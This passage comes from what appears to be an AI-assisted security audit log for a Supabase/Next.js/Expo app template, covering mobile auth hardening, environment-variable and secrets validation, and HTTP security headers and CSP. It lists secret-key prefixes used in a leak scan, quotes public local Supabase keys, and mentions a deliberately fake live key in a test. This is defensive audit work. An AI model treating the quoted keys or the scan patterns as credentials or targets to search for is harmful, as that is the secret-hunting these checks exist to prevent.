- PKCE verifier owned by supabase-js (`flowType: 'pkce'` is the default in the native client). The OAuth handler explicitly does NOT generate a manual challenge — the comment in `oauth.ts:5-8` is exemplary about why.
- Password recovery has a documented threat model: the rejected fallback (`getSession()`) is called out in `update-password.tsx:43-50` as account-takeover-on-shared-device, with the security-vs-edge-case trade-off explained. This is the gold standard for security-comment-in-code.
- The push deep-link allowlist (`route-allowlist.ts`) is one of the most thoroughly-hardened input sanitizers in the codebase: protocol-relative URLs, query strings, fragments, backslash, control chars (including U+200B / U+2028 / U+2029), path traversal in 4 encoding variants, exact-prefix matching with trailing-slash guard. Admin paths explicitly excluded with a security comment.
- Admin route gate (`admin/_layout.tsx:23-28`) is server-RLS-first (the comment says so explicitly), with client-side UI shielding as a defense-in-depth flicker reducer, not as the primary gate.
- Sign-out from password-recovery flow invalidates OTHER active sessions (`update-password.tsx:118-122`), best practice that prevents stolen-recovery-link continued access.
- The auth-context race-condition fix (`auth-context.tsx:40-77`) handles the rare INITIAL_SESSION-vs-getSession ordering with a ref guard and documents WHY each branch exists.
- Push token registration is per-user-throttled, retry-capped (3 attempts, 30-min cooldown), and cancellable across user switches.
- Avatar upload sanitizes storage REST errors via `toUploadUserMessage` before any error reaches the UI — raw "new row violates row-level security policy" cannot reach end users.
- Legal HTML renderer ships a custom 13-tag parser (htmlparser2) with both upstream sanitizer trust AND parse-time scheme rejection. Defense-in-depth done right.
- `_layout.tsx` `safeRequire` pattern allows Expo Go to load the layout even when `expo-notifications` is unavailable (SDK 53+) without compile-time forking — keeps developer onboarding friction low.
- Error boundary hides raw error messages in production (`error-boundary-screen.tsx:67-70`) using `__DEV__` gate. Mirrors what `observability/index.ts` should do (see P3 nit).

### Standards / rule improvement opportunities

`agent-os/standards/frontend/fork-checklist-mobile.md` covers identifiers and brand color but does NOT mention:
- iOS infoPlist privacy strings (NSPhotoLibraryUsageDescription etc.) — App Store rejection trap
- `NSAllowsLocalNetworking` dev-vs-prod split — see P2 finding above
- `eas.json` production profile completion — code signing, env block, release channel

Proposed addition (one section to `fork-checklist-mobile.md`, "Production hardening" subsection):
```
Before first production EAS build:
1. Remove `NSAllowsLocalNetworking: true` from `expo.ios.infoPlist.NSAppTransportSecurity` (only needed for local Supabase). OR move it behind a dev-only override in `app.config.ts`.
2. Populate `expo.ios.infoPlist.NS{Photo,Camera,Contacts,Location,Microphone}UsageDescription` strings for every permission your app requests at runtime.
3. Complete `eas.json` profiles: `production` MUST declare `credentialsSource`, `env`, and a release channel.
```

Wait for human authorization before editing the standard.

### Verdict

**Approve.** The mobile attack surface is small, well-defended, and the high-impact failure modes (token storage, deep-link handling, OAuth flow, role gating, error sanitization) all pass cleanly. The 1 P2 (`NSAllowsLocalNetworking`) is a fork-time trap that does not affect the template itself; bundle into the next fork-checklist-mobile.md hardening pass. The 1 P3 (push token cleanup) is a real shared-device leak with one-clean-fix-path (delete row before signOut). The remaining items are template polish (defense-in-depth on legal links, path sanitization on avatar resolver, `__DEV__` gate on console.error). No release blockers, no regressions, no re-flags of iter-7/8 closed items.

Mobile posture summary across iter-7/8/9:
- iter-7 closed 3 mobile findings (avatar EF bypass deferred to DEBT-014, client.native console.error refactor, errorReporter swap point declared)
- iter-8 closed 1 mobile finding (errorReporter wired), flagged 1 pre-existing (segments tuple)
- iter-9 Domain 1 closed the pre-existing segments tuple bug; this Domain 6 audit found 1 new P2 (ATS) + 1 new P3 (push token cleanup) + 3 lower

Net trend: improving. Mobile is the strongest-secured surface in the template after the auth layer.

No findings re-flag closed iter-7/8 items. The new findings target fork-time hardening (ATS, eas.json, infoPlist strings) more than runtime exploit paths.

---

## Iter-9 results: Domain 5 Secrets / Environment Variables / Config Split (2026-05-22)

Scoped secrets+env+config audit on `dev` (clean tree, post-iter-8). Reviewer: security-reviewer (opus). Scope: `apps/web/.env.example`, `apps/mobile/.env.example`, `apps/web/lib/env.ts`, `apps/mobile/src/lib/env.ts`, `supabase/config.toml`, `scripts/{dev-start.sh,sync-mobile-env.mjs,create-project.sh,squash-to-main.sh}`, `.gitignore`, `.templateignore`, `apps/mobile/app.json`, `.github/workflows/*.yml`, `docs/fork-guide.md`, `CLAUDE.md`, `README.md`, plus repo-wide grep for `sk_*`, `pk_live_`, `whsec_`, `re_`, `phc_`, `phx_`, `sb_secret_`, JWT literals `eyJ...`, real email domains, real-looking UUIDs.

Final tally: **P0=0, P1=2 new, P2=2 new, P3=2 new, Nit=1 new.** No P0 leak. No service-role key in any `NEXT_PUBLIC_*` / `EXPO_PUBLIC_*` var (verified by grep). No real secret committed (verified by `git log --all --full-history -- ".env*"` + repo-wide grep). The two P1s are validation gaps that propagate to every fork: secrets consumed by code but not in the Zod schema or not in `.env.example`. The P2s are dev/prod split holes and config drift from a sister project. No regressions of closed iter-7/8 items.

| ID | Severity | Domain | File:Line | Description | Status | Fixed In |
|----|----------|--------|-----------|-------------|--------|----------|
| secrets:env.ts:openrouter_unvalidated_undocumented | P1 | Env validation | `apps/web/lib/env.ts:5-11` + `apps/web/.env.example` (absent) + `apps/web/app/api/ai/chat/route.ts:28` | `OPENROUTER_API_KEY` is read in production code (`getModel()` in the AI streaming route) but is NOT registered in the Zod `server` schema in `lib/env.ts` AND is NOT documented in `apps/web/.env.example`. Two independent failures: (a) the env-management standard `agent-os/standards/global/env-management.md` says "validate all env vars at build time, import env object everywhere"; this var bypasses t3-env and is read via raw `process.env.OPENROUTER_API_KEY`. (b) Forks have no breadcrumb that this var exists. Today the route degrades gracefully (returns 503 with `logError("OPENROUTER_API_KEY missing")`) so it is not a crash, but a fork developer enabling AI chat will discover this only by reading `route.ts`. Combined effect: AI chat appears broken with no signal pointing at the missing env var. Fix: (1) add `OPENROUTER_API_KEY: z.string().startsWith("sk-or-").optional()` to `lib/env.ts` `server` block + the `runtimeEnv` map; (2) add `# --- AI streaming (optional) ---\n# OPENROUTER_API_KEY=sk-or-v1-...` block in `.env.example`. | Open | -- |
| secrets:env.ts:auth_providers_unvalidated | P1 | Env validation | `apps/web/lib/env.ts:12-24` + `apps/web/components/auth/oauth-buttons.tsx:39` | `NEXT_PUBLIC_AUTH_PROVIDERS` is documented in `.env.example:58` AND consumed in client code (`oauth-buttons.tsx:39` via raw `process.env.NEXT_PUBLIC_AUTH_PROVIDERS`) but is NOT registered in the Zod `client` schema in `lib/env.ts`. Same standard violation as the OPENROUTER row. Today the component fails-open (empty string yields empty provider list, no OAuth buttons render) so it is not a crash; the gap is that a fork that misspells `NEXT_PUBLIC_AUTH_PROVIDERS=googel` will see no OAuth buttons and no breadcrumb. Build-time validation would catch typos. Fix: add `NEXT_PUBLIC_AUTH_PROVIDERS: z.string().optional()` to `lib/env.ts` `client` block + `runtimeEnv` map; then change the component to import `env` from `@/lib/env` (same one-shot as the OPENROUTER fix). Optional hardening: validate against the closed set `z.enum(["google","github","apple"]).array()` after split. | Open | -- |
| secrets:config.toml:findmyhome_domain_leaked | P2 | Config drift / Production safety | `supabase/config.toml:271` | The commented-out `[auth.email.smtp]` example has `admin_email = "no-reply@mail.findmyhome.dev"`. `findmyhome.dev` is the maintainer's other project (template-internal real domain leaked into a forkable template). Three downstream issues: (a) fork developers uncommenting the block will send password-reset emails From= a domain they don't own, which Resend will reject (no SPF/DKIM); (b) if a fork DOES own a similar real domain, they may not notice the placeholder and ship with the wrong From; (c) it leaks the maintainer's other project name into every fork. Fix: change line 271 to `# admin_email = "no-reply@mail.example.com"` (matches the pattern used by `lib/email/index.ts:42` and `supabase/functions/_shared/email.ts:39`). Standard SSoT: `~/.claude/agent-os/standards/global/vendor-placeholder-strings.md`. | Open | -- |
| secrets:config.toml:enable_signup_no_prod_override | P2 | Dev/prod config split | `supabase/config.toml:185, 471-493` | `[auth] enable_signup = true` is correct for dev (open signups during template tryout) but stays `true` if the fork uncomments `[remotes.production]` without overriding. Forks that intend an invite-only or admin-only app will silently ship public signup enabled. The production-override block (471-493) is exemplary for `[auth.email]` and `[auth.sessions]` (each adds a tightened example), but does NOT include `[remotes.production.auth] enable_signup = false` as a commented hint. Standard `~/.claude/agent-os/standards/global/dev-vs-prod-config-split.md` should apply here. Fix: add a commented `[remotes.production.auth] enable_signup = false  # set false for invite-only apps; leave true for consumer SaaS` inside the production override block. Sister of `config:supabase:auth_session_24h` (iter-7 closed) and `auth:config-toml:prod_email_sent_rate_limit_unhinted` (iter-9 Domain 1 P3 still open). | Open | -- |
| secrets:env-variables-standard:stale_root_env_example_path | P3 | Documentation drift | `agent-os/standards/supabase/env-variables.md:28` | Standard says "root `.env.example` documents every variable". The root file no longer exists (removed in commit `86d8eaff` "fix: remove redundant root .env.local.example (ADR-0063 Rule #4)"; canonical location is now `apps/web/.env.example`). A fork developer reading this standard will look in the wrong place. Re-confirmed by `ls` (no `.env.example` at repo root) and by gitignore inspection. Fix: change line 28 to "Reference: `apps/web/.env.example` documents every variable (web + mobile + optional integrations)." | Open | -- |
| secrets:supabase-foundation:expo_key_alias_buried | P3 | Documentation | `docs/database/supabase-foundation.md` (Expo section, long paragraph) | The note "Supabase dashboard 'Connect' snippet for Expo may label the key as `EXPO_PUBLIC_SUPABASE_KEY`; use the same string value here under `EXPO_PUBLIC_SUPABASE_PUBLISHABLE_KEY`" is hidden inside a wall-of-text paragraph. When a fork copies the var name from the Supabase dashboard, they will set `EXPO_PUBLIC_SUPABASE_KEY` and the mobile app will throw a generic `Invalid environment variables. Check .env.local` from `apps/mobile/src/lib/env.ts:26` with no hint about the rename. Fix: (a) lift the alias note into a hard-to-miss callout in the foundation doc; (b) extend `apps/mobile/src/lib/env.ts:23` error path to detect `process.env.EXPO_PUBLIC_SUPABASE_KEY` being set when `EXPO_PUBLIC_SUPABASE_PUBLISHABLE_KEY` is empty and throw a specific message ("Supabase dashboard exports this as EXPO_PUBLIC_SUPABASE_KEY; rename to EXPO_PUBLIC_SUPABASE_PUBLISHABLE_KEY"). | Open | -- |
| secrets:env.ts:supabase_service_role_key_optional | Nit | Env validation (defense-in-depth) | `apps/web/lib/env.ts:6` | `SUPABASE_SERVICE_ROLE_KEY: z.string().min(1).optional()`. Required only by `createServiceClient()` (service.ts:14 throws at call time, not at boot). The optional declaration is intentional. Defense-in-depth would also add a `startsWith` shape check (e.g. `startsWith("sb_secret_")` or `startsWith("eyJ")`) so a fork that mistakenly pastes a publishable key into the service-role slot fails at boot instead of at first admin RPC call. Same applies to `RESEND_API_KEY` (could check `startsWith("re_")`). Both are nits, not blockers. | Open | -- |

### Env vars inventory (Pareto template)

Confirmed against `apps/web/.env.example`, `apps/web/lib/env.ts`, `apps/mobile/.env.example`, `apps/mobile/src/lib/env.ts`, `supabase/config.toml`, all code consumers via grep.

| Variable | Documented in `.env.example` | Validated (Zod) | Exposure | Used by | Notes |
|---|---|---|---|---|---|
| `SUPABASE_URL` | yes (web/22) | NO (server, used by tests) | server-only | integration tests (`multi-user-rls.integration.test.ts:40`, `edge-functions.integration.test.ts`) | Test-time only; redundant with `NEXT_PUBLIC_SUPABASE_URL` in production code |
| `SUPABASE_SERVICE_ROLE_KEY` | yes (web/23) | yes (optional) | server-only | `createServiceClient()`, EFs via Deno, tests | Correct exposure; see Nit row above for shape-check suggestion |
| `NEXT_PUBLIC_SUPABASE_URL` | yes (web/31) | yes (required) | client-bundled (safe) | All web Supabase clients, CSP builder in `next.config.ts` | Public by Supabase design (RLS bounds) |
| `NEXT_PUBLIC_SUPABASE_PUBLISHABLE_KEY` | yes (web/32) | yes (required) | client-bundled (safe) | All web Supabase clients | Public anon key (RLS bounds) |
| `NEXT_PUBLIC_SITE_URL` | yes (web/36) | yes (required) | client-bundled (safe) | JSON-LD, sitemap, OG tags, auth redirects | Public |
| `NEXT_PUBLIC_POSTHOG_KEY` | yes (web/40, commented) | yes (optional) | client-bundled (safe by PostHog design) | Observability shim | |
| `NEXT_PUBLIC_POSTHOG_HOST` | yes (web/41, commented) | yes (optional URL) | client-bundled (safe) | Observability shim, CSP builder | |
| `NEXT_PUBLIC_OBSERVABILITY_ENABLED` | yes (web/42, commented) | yes (optional) | client-bundled (safe) | Observability gate (off by default) | |
| `POSTHOG_API_KEY` | yes (web/46, commented) | yes (optional) | server-only | `next.config.ts` source-map upload | Build-time only |
| `POSTHOG_PROJECT_ID` | yes (web/47, commented) | yes (optional) | server-only | `next.config.ts` source-map upload | |
| `NEXT_PUBLIC_TERMS_VERSION` | yes (web/51) | yes (optional) | client-bundled (safe) | Consent tracking | |
| `NEXT_PUBLIC_PRIVACY_VERSION` | yes (web/52) | yes (optional) | client-bundled (safe) | Consent tracking | |
| `NEXT_PUBLIC_AUTH_PROVIDERS` | yes (web/58) | **NO** | client-bundled (safe) | `oauth-buttons.tsx:39` (raw `process.env`) | **P1: missing from Zod schema** |
| `RESEND_API_KEY` | yes (web/62, commented) | yes (optional) | server-only | `lib/email/index.ts`, EF `_shared/email.ts` | |
| `RESEND_FROM_EMAIL` | yes (web/63, commented) | yes (optional) | server-only | same | Default `noreply@example.com` |
| `SHADCNBLOCKS_API_KEY` | yes (web/67, commented) | NO | local-only (CLI) | Block install (no runtime use) | Local dev only |
| `OPENROUTER_API_KEY` | **NO** | **NO** | server-only | `app/api/ai/chat/route.ts:28` | **P1: undocumented + unvalidated** |
| `ALLOWED_ORIGINS` | NO | NO (Deno-validated at module load) | server-only (EFs) | `supabase/functions/_shared/cors.ts:8` | Already flagged P2 in iter-9 Domain 3 |
| `ENV` | NO | NO | server-only (EFs) | `supabase/functions/_shared/cors.ts:13` | Gate for ALLOWED_ORIGINS prod check; flagged in Domain 3 |
| `EXPO_PUBLIC_SUPABASE_URL` | yes (mobile/9) | yes (required URL) | client-bundled (safe) | mobile client | |
| `EXPO_PUBLIC_SUPABASE_PUBLISHABLE_KEY` | yes (mobile/10) | yes (required) | client-bundled (safe) | mobile client | Dashboard alias risk (see P3) |
| `EXPO_PUBLIC_POSTHOG_KEY` | yes (mobile/13, commented) | NO | client-bundled (safe by design) | mobile observability shim | Mobile env.ts only validates Supabase pair |
| `EXPO_PUBLIC_POSTHOG_HOST` | yes (mobile/14, commented) | NO | client-bundled (safe) | mobile observability shim | |
| `EXPO_TOKEN` | NO (CI-only, GitHub Secret) | N/A | CI-only | `.github/workflows/{mobile-preview,mobile-production,eas-update}.yml` | Documented in `docs/fork-guide.md:124` |
| `EXPO_APPLE_ID` | NO (CI-only) | N/A | CI-only | `mobile-production.yml:86` | |
| `EXPO_APPLE_APP_SPECIFIC_PASSWORD` | NO (CI-only) | N/A | CI-only | `mobile-production.yml:87` | |
| `SUPABASE_AUTH_GOOGLE_CLIENT_ID` | NO | NO | server-only (config.toml) | `supabase/config.toml:354` | Documented inline in config.toml |
| `SUPABASE_AUTH_GOOGLE_SECRET` | NO | NO | server-only | `config.toml:356` | Documented inline in config.toml |
| `SUPABASE_AUTH_EXTERNAL_APPLE_SECRET` | NO | NO | server-only | `config.toml:368` | Documented inline in config.toml |
| `SUPABASE_AUTH_SMS_TWILIO_AUTH_TOKEN` | NO | NO | server-only | `config.toml:324` | Documented inline in config.toml |
| `S3_HOST`, `S3_REGION`, `S3_ACCESS_KEY`, `S3_SECRET_KEY` | NO | NO | server-only | `config.toml:441-447` (experimental orioledb) | Experimental; OK to omit |
| `OPENAI_API_KEY` | NO | NO | server-only (Studio AI) | `config.toml:95` | Studio-only; OK to omit |

Summary: 2 P1 gaps (unvalidated server-side OpenRouter key, unvalidated client-side AUTH_PROVIDERS). Everything else is correctly classified by exposure (no service-role / webhook secret in a client-bundled var).

### Config split analysis (`supabase/config.toml` dev vs prod)

| Setting | Dev value | Prod-override hint present? | Risk for forks |
|---|---|---|---|
| `[auth] enable_signup` | true | **NO** | P2 (open signups by default if invite-only intended) |
| `[auth] enable_anonymous_sign_ins` | false | n/a | safe |
| `[auth] minimum_password_length` | 8 | not in override (8 is OK in prod) | safe |
| `[auth.rate_limit] email_sent` | 2/h | **NO** in override (still 2/h in prod) | P3 open from Domain 1 (`prod_email_sent_rate_limit_unhinted`) |
| `[auth.rate_limit] sign_in_sign_ups` | 10 | not in override (10/5min reasonable in prod) | safe |
| `[auth.email] enable_confirmations` | true | yes (478-480) | safe (template ships prod-safe default) |
| `[auth.email] double_confirm_changes` | false | NO (could be true in prod) | nice-to-have (not flagged; default acceptable) |
| `[auth.email] secure_password_change` | false | yes (482) | safe |
| `[auth.email] max_frequency` | 60s | yes (484) | safe |
| `[auth.sessions] timebox` | 24h | yes (487-493) | safe |
| `[auth.sessions] inactivity_timeout` | 8h | yes | safe |
| `[auth.email.smtp]` example admin_email | `no-reply@mail.findmyhome.dev` | n/a | **P2 (findmyhome_domain_leaked)** |
| `[storage.buckets.avatars] public` | true | not in override | documented (ADR-0092); intentional |

### Git history check

`git log --all --full-history -- ".env*"` returned 5 commits, all documentation/refactor:

| Commit | Notes |
|---|---|
| `86d8eaff` | "remove redundant root .env.local.example (ADR-0063 Rule #4)" -- moved to apps/web/ |
| `cac0254f` | "move .env.example from root to apps/web/" |
| `b37bf072` | "docs: sync env examples, standards, and lifecycle docs from Wave 3 + monorepo work" |
| `d84e79f8` | "refactor: structure and config improvements (auth components, tsconfig, scripts)" |
| `80520d90` | "feat(mobile): Phase 3 mobile app bootstrap with Expo SDK 55" |

NO `.env.local`, `.env.production`, or `.env` (without `.example`) was ever committed. Gitignore covers all relevant patterns (`.env*.local`, `.env`, `.env.development`, `.env.staging`, `.env.production`). The well-known local Supabase demo JWT (`eyJ...CRXP1A7WOeoJeXxjNni43kdQwgnWNReilDMblYTn_I0`) appears in `.github/workflows/mobile-e2e.yml:57` and the integration test, both correctly identified inline as "public local key, ships with supabase init; not a secret". Same for `sb_publishable_ACJWlzQHlZjBrEguHvfOxg_3BJgxAaH` (local default).

### CI / GitHub Actions secrets review

| Workflow | Secrets used | Logged? | Notes |
|---|---|---|---|
| `web-ci.yml` | `NEXT_PUBLIC_SUPABASE_URL`, `NEXT_PUBLIC_SUPABASE_PUBLISHABLE_KEY`, `NEXT_PUBLIC_SITE_URL` (all public by design) | no | Defaults to local placeholders if secret unset; correctly placeholder for build-only |
| `mobile-preview.yml` | `EXPO_TOKEN` | no | Skip-with-warning if missing (good fork ergonomics) |
| `mobile-production.yml` | `EXPO_TOKEN`, `EXPO_APPLE_ID`, `EXPO_APPLE_APP_SPECIFIC_PASSWORD` | no | Skip-with-warning if missing; Apple secrets never echoed |
| `mobile-e2e.yml` | none (uses well-known local keys) | inline JWT (PUBLIC LOCAL KEY, justified by comment) | safe |
| `eas-update.yml` | `EXPO_TOKEN` | uses `env: UPDATE_*` to avoid shell injection on user inputs | exemplary |

No `secret-in-log` pattern detected. `EXPO_APPLE_APP_SPECIFIC_PASSWORD` flows through an `env:` block straight to `eas submit --non-interactive`, never echoed. CI workflow files do not invoke `set -x` or `echo` against secret env vars.

### Placeholder hygiene (forkable template)

| File | Placeholders | Markers consistent? |
|---|---|---|
| `apps/mobile/app.json` | `<FILL_IN>` x2 (owner, projectId) | yes, with inline `_fork_checklist` field |
| `supabase/config.toml` | `<FILL_IN_PROD_DOMAIN>` x2, `abcdefghijklmnopqrst` x1 (project_id placeholder) | yes, with inline FORK CHECKLIST comment block |
| `.claude/rules/supabase-project.md` | `<FILL_IN>` x6 (preview + prod) | yes, with "This is a template project" header |
| `apps/web/.env.example` | `your-anon-key`, `your-service-role-key`, `your-*-key` | mixed style; `your-X` placeholder pattern |
| `apps/mobile/.env.example` | `your-anon-key-here` | matches mobile style |
| `CLAUDE.md` | none, but contains `linear.app/pko/project/pareto-boilerplate-c6b533dd3cc7` (the maintainer's PKO workspace URL) | acceptable as the canonical PM URL is documented in fork-guide as something forks customize |
| `docs/fork-guide.md` | named placeholders (`<project-name>`, `<prod-ref>`) | clear, with explicit "what to change" tables |

Sole defect: `supabase/config.toml:271` `admin_email = "no-reply@mail.findmyhome.dev"` (P2 above). The other placeholder vocabulary is internally consistent. Standard `~/.claude/agent-os/standards/global/vendor-placeholder-strings.md` is followed in `app.json` + `config.toml`; the `findmyhome` leak is an isolated regression.

### Standards gaps

1. `agent-os/standards/global/env-management.md` shows the t3-env Zod pattern with two server vars only. Forks copying this pattern need a richer example showing 3+ vars including a string-prefix shape check (`startsWith("sk-or-")`, `startsWith("whsec_")`). Not P0/P1; artifact polish. Sister of the `secrets:env.ts:supabase_service_role_key_optional` nit.
2. The dev-vs-prod-config-split standard (`~/.claude/agent-os/standards/global/dev-vs-prod-config-split.md`) is followed for `[auth.email]` and `[auth.sessions]` but NOT for `[auth] enable_signup` or `[auth.rate_limit]`. Either extend the standard with a checklist of "settings that MUST appear in the production-override block" or leave the standard as-is and treat the missing overrides as `should-fix`. Recommend the former.
3. No standard for "env var consumed in code but missing from `.env.example` or `lib/env.ts`" check. The 2 P1 findings here (`OPENROUTER_API_KEY`, `NEXT_PUBLIC_AUTH_PROVIDERS`) would be caught at edit-time by a grep-based rule that fails when `process.env.X` is used but `X` is not in `apps/*/.env.example` AND not in `lib/env.ts`. Wait for human authorization before adding the rule.

### Positive observations (Secrets / Config)

- `lib/supabase/service.ts` enforces `"server-only"` import + throws if `SUPABASE_SERVICE_ROLE_KEY` missing; service key cannot ship to the client bundle.
- `apps/web/lib/env.ts` correctly partitions vars into `server` (no prefix) and `client` (`NEXT_PUBLIC_*`); t3-env catches a misclassification at build time.
- `apps/mobile/src/lib/env.ts` uses plain Zod (t3-env is Next-only) and fails-fast at module load if Supabase URL/key are missing.
- `.gitignore` covers `.env`, `.env.local`, `.env.development`, `.env.staging`, `.env.production`, plus crypto keys (`*.pem`, `id_rsa*`, `id_ed25519*`), cloud creds (`credentials.json`, `*service-account*.json`, `*-firebase-adminsdk*.json`, `google-services.json`, `GoogleService-Info.plist`), Terraform state, and `.mcp.json` (contains API keys). More comprehensive than most templates.
- `.templateignore` correctly excludes `.env.local`, `.archive`, `trees/`, `plan-status.yml`, project-specific CLAUDE.md, MEMORY.md, AGENTS.md, docs/qa, docs/security, and Pareto-internal ADRs. Forks start clean.
- The well-known local Supabase JWT in CI + integration tests carries an inline comment ("Local Supabase anon key (public, ships with supabase init; not a secret)") preventing future reviewers from mis-flagging it.
- `mobile-production.yml` uses `EXPO_APPLE_*` secrets via `env:` block (never via shell expansion), and the workflow has an opt-in "production" GitHub environment gate (commented but documented).
- `mobile-preview.yml` and `mobile-production.yml` skip gracefully with a `::warning::` instead of failing when `EXPO_TOKEN` is unset, which is the right fork ergonomics (fresh fork CI passes without store keys).
- `dev-start.sh` auto-injects local Supabase keys into `apps/web/.env.local`, which prevents the "user pasted prod key into local .env.local" class of accidents because the script always overwrites with locally-generated keys.
- `sync-mobile-env.mjs` propagates only `NEXT_PUBLIC_SUPABASE_URL` + `NEXT_PUBLIC_SUPABASE_PUBLISHABLE_KEY` into mobile (never `SUPABASE_SERVICE_ROLE_KEY`). Hard-coded SAFE allowlist defends against future "let me also sync the service key" mistakes.
- `supabase/config.toml` uses `env(VAR_NAME)` substitution for every secret (Twilio, Google, Apple, S3, OpenAI). No secret string literals in committed config.
- The production override block (449-493) is exemplary: comments explain WHY each setting is tightened in prod (account enumeration, brute-force, mailbox spam) and lists explicit recommended profiles (fintech / internal / consumer SaaS).
- `mobile-e2e.yml` does NOT use `set -x` or echo workflow secrets; `eas-update.yml` uses `env:` to pass `workflow_dispatch` inputs to avoid shell injection (canonical pattern, often missed).
- No real secret (`sk_live_`, `pk_live_`, `whsec_`, `re_`, `phc_*` real value, `phx_*` real value) was found anywhere in the tracked tree by repo-wide grep. Only stripe-style prefixes appear in (a) standards documentation explaining the format, (b) `apps/web/.env.example:67` as a clear `your_key` placeholder, (c) a test fixture in `errors-zod-sanitization.test.ts` that DELIBERATELY constructs `sk_live_AAABBBCCC` to assert the error sanitizer redacts it.

### Re-audit of iter-7/8 baseline (Secrets/Config scope only)

| Prior item | Verification | Status |
|---|---|---|
| Service-role key in client bundles | `env.ts:5-11` keeps `SUPABASE_SERVICE_ROLE_KEY` in `server` block; `lib/supabase/service.ts:1` enforces `"server-only"`; no grep matches for service-role under any `NEXT_PUBLIC_*` or `EXPO_PUBLIC_*` var | Resolved |
| `.env.local` in git history | `git log --all --full-history -- ".env*"` returns only `.env.example` doc commits | Resolved (never committed) |
| Gitignore covers `.env*.local`, `.env*`, crypto keys, cloud creds | Confirmed | Resolved |
| Stripe webhook secrets | Not used (no Stripe integration in template) | N/A |
| OAuth provider secrets via `env(...)` substitution | `config.toml:354,356,368,324` all use `env(...)` form; no literal | Resolved |
| `auth:config-toml:prod_email_sent_rate_limit_unhinted` (Domain 1) | Same file `supabase/config.toml` -- still open per Domain 1 ledger | Open (Domain 1) |
| `config:env:allowed_origins_undocumented` (Domain 3) | `apps/web/.env.example` still does not mention `ALLOWED_ORIGINS` | Open (Domain 3) |

### Verdict

**Approve with Suggestions.** Secrets posture is strong: zero P0, no leaked secret, no service-role key in any client bundle, gitignore is more comprehensive than most templates, CI handles Expo + Apple secrets correctly without log exposure. The two P1s are validation gaps (env vars consumed by code but not in the Zod schema and/or not in `.env.example`); they propagate to every fork as silent failures. Fix in the next squash hardening pass alongside the open Domain 1 (`prod_email_sent_rate_limit_unhinted`) and Domain 3 (`config:env:allowed_origins_undocumented`) items: bundle all "production-override block missing hint" + "env-var-undocumented" findings into one follow-up commit.

No findings re-flag closed iter-7/8 items. No standards need rewrites (the gaps are improvement opportunities, not corrections).

### Post-run improvement radar

[skill-radar: nice-to-have] `~/.claude/skills/security-review/SKILL.md` covers "P2 Medium: process.env.VARIABLE accessed directly without a validated env module" but does not surface the symmetric case "env var IS validated in the schema BUT not documented in `.env.example`" (or vice-versa). This run flagged two P1s of that exact class (`OPENROUTER_API_KEY`, `NEXT_PUBLIC_AUTH_PROVIDERS`). Where to add: under the "P2 Medium: Config and Hygiene" section, add a row: ".env.example must be a strict superset of every `process.env.X` reference in code AND every key in `lib/env.ts`. Drift in either direction is a should-fix." Source signal: two P1s in this run from this exact mismatch.

Apply via `/skill-creator` (edit mode) or by editing `~/.claude/skills/security-review/SKILL.md` directly after human authorization.

---

## Iter-9 results: Domain 4 Frontend / Security Headers / CSP / XSS (2026-05-22)

Scope: `apps/web/next.config.ts` (all security headers + CSP), `apps/web/app/(marketing)/**` (landing + legal pages), `apps/web/app/(auth)/**` (auth forms + error page + callback/confirm), `apps/web/app/(app)/portal/**` + `(app)/admin/**` (protected data rendering), `apps/web/components/**` (all components incl. shadcn/ui), `apps/web/lib/sanitize-html.ts` + sanitization call sites, `packages/ui/src/index.ts` (intentional stub per ADR-0060), `packages/validators/src/**`. No `apps/web/middleware.ts` exists (template uses `lib/supabase/proxy.ts` invoked from a parent middleware). No `apps/web/lib/seo/` directory exists.

Final tally: **P0=0, P1=0, P2=2 new, P3=4 new, Nit=1 new**. No regressions, no re-flagged iter-7/8/9-prior items. Headers + CSP posture is strong; the gaps are template fork-ergonomics issues and missing defense-in-depth directives that propagate to every fork. Approve with Suggestions.

### Summary by severity

| Severity | Count | Status |
|---|---|---|
| P0 critical | 0 | -- |
| P1 high | 0 | -- |
| P2 medium | 2 | Open |
| P3 low | 4 | Open |
| Nit | 1 | Open |

### Headers matrix (apps/web/next.config.ts)

| Header | Current value | Expected (standard `security-headers.md`) | Pass? | Notes |
|---|---|---|---|---|
| Strict-Transport-Security | `max-age=63072000; includeSubDomains; preload` | `max-age=63072000; includeSubDomains; preload` | PASS | 2-year HSTS with preload |
| X-Frame-Options | `SAMEORIGIN` | `SAMEORIGIN` | PASS but conflicts with CSP `frame-ancestors 'none'` (see frontend:next-config:xfo-csp-frame-ancestors-mismatch) |
| X-Content-Type-Options | `nosniff` | `nosniff` | PASS | -- |
| Referrer-Policy | `strict-origin-when-cross-origin` | `strict-origin-when-cross-origin` | PASS | -- |
| Permissions-Policy | `camera=(), microphone=(), geolocation=(), browsing-topics=()` | `camera=(), microphone=(), geolocation=(), payment=(self)` | PARTIAL (see frontend:next-config:permissions-policy-incomplete) |
| Cross-Origin-Opener-Policy | `same-origin` | optional | PASS (bonus) | Spectre mitigation |
| X-DNS-Prefetch-Control | `on` | not required | PASS (informational) | -- |
| X-XSS-Protection | `0` | `0` or absent | PASS | Correctly disabled (legacy header) |
| Content-Security-Policy | see CSP breakdown below | see standard | PARTIAL | Missing `form-action`, `base-uri` |

### CSP directive breakdown (apps/web/next.config.ts:25-69)

| Directive | Current | Analysis |
|---|---|---|
| `default-src` | `'self'` | Correct restrictive baseline |
| `script-src` | `'self' 'unsafe-inline'` (+ `'unsafe-eval'` dev-only) (+ PostHog when configured) | `'unsafe-inline'` documented as required for Next.js hydration scripts. Path to nonce-based CSP tracked in code comment. `'unsafe-eval'` correctly gated to dev (PASS). |
| `style-src` | `'self' 'unsafe-inline'` | `'unsafe-inline'` required for Tailwind v4 + shadcn (PASS for current architecture) |
| `connect-src` | `'self' https://*.supabase.co wss://*.supabase.co` (+ localhost in dev) | Correctly fences dev-only URLs behind `if (supabaseUrl && !supabaseUrl.includes(".supabase.co"))` (PASS) |
| `img-src` | `'self' data: blob: https://*.supabase.co` | Adequate for Supabase storage + uploads. Forks adding social auth need to extend. Documented in TODO comment (PASS as template) |
| `font-src` | `'self'` | Geist loads via next/font (self-hosted at build); PASS |
| `worker-src` | `'self' blob:` | blob: needed for some Next workers (PASS) |
| `object-src` | `'none'` | PASS (defense against Flash/legacy plugin XSS) |
| `frame-ancestors` | `'none'` | Stricter than X-Frame-Options SAMEORIGIN (see P3 finding) |
| `form-action` | NOT SET | MISSING (P2) |
| `base-uri` | NOT SET | MISSING (P2) |
| `upgrade-insecure-requests` | NOT SET | OPTIONAL (HSTS covers); nice-to-have |
| `media-src` | NOT SET (inherits `default-src 'self'`) | Adequate for current template |

### Findings

| ID | Severity | Domain | File:Line | Description | Status | Fixed In |
